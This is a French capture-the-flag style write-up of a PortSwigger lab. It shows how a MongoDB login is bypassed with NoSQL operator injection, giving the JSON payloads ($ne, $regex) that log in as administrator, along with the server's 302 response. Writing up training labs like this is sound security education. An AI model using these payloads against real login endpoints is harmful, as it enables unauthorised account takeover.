---
icon: database
---

# Bypass de l’authentification via injection d’opérateurs NoSQL

### Exploiting NoSQL operator injection to bypass authentication

{% embed url="https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-bypass-authentication" %}

**Contexte du laboratoire**

La fonctionnalité de connexion de ce laboratoire repose sur une base de données **MongoDB (NoSQL)**.\
Elle est vulnérable aux **injections NoSQL via des opérateurs MongoDB**.

**Objectif :**\
Se connecter à l’application en tant que **utilisateur `administrator`** sans connaître son mot de passe.

Des identifiants valides sont fournis pour un utilisateur standard :

* **wiener : peter**

<figure><img src="../../.gitbook/assets/{20190601-DCE3-410B-8676-26CEE7EAFFF2}.png" alt=""><figcaption></figcaption></figure>

**Fonctionnement du formulaire de connexion**

Un panneau de login est présent.\
La requête envoyée au serveur via **POST** est au format JSON :

```json
{
    "username":"wiener",
    "password":"peter"
}
```

**Tentative d’injection avec opérateur `$ne`**

Une première idée consiste à forcer l’authentification de l’administrateur en indiquant que son mot de passe est “différent de x” :

```json
{
  "username": "administrator",
  "password": { "$ne": "x" }
}
```

Cette tentative **ne fonctionne pas** dans ce cas précis.

<figure><img src="../../.gitbook/assets/{D656CF81-4BD4-4C69-9223-492E3F47DB1F}.png" alt=""><figcaption></figcaption></figure>

**Contournement avec l’opérateur `$regex`**

L’injection est possible en utilisant l’opérateur **`$regex`**, qui permet de faire correspondre des motifs sur les champs.

**Exemple fonctionnel avec l’utilisateur&#x20;**_**wiener**_

```json
{
  "username": {
    "$regex": "wie.*"
  },
  "password":  "peter"
}
```

Cette requête correspond à tout utilisateur dont le nom commence par `wie`.

**Accès en tant qu’administrateur sans mot de passe**

Sans connaître le mot de passe de l’administrateur, on peut utiliser la combinaison suivante :

```json
{
  "username": {
    "$regex": "^a"
  },
  "password": {
    "$ne": "x"
  }
}
```

**Interprétation logique :**

> « Donne-moi un utilisateur dont le nom commence par **a**\
> et dont le mot de passe **n’est pas égal à x** »

**Résultat**

Le serveur accepte la requête et répond avec un **302 Found**, indiquant une authentification réussie.

Un nouveau cookie de session est renvoyé :

`Set-Cookie: session=1jnvdOe3aaWIAyrj3WzRRJA1X40Ma1QU`

<figure><img src="../../.gitbook/assets/{1FE316B6-4F4A-458F-A7D8-8CBA0F820A2E}.png" alt=""><figcaption></figcaption></figure>

L’accès à l’application est désormais effectué en tant qu’**administrator**
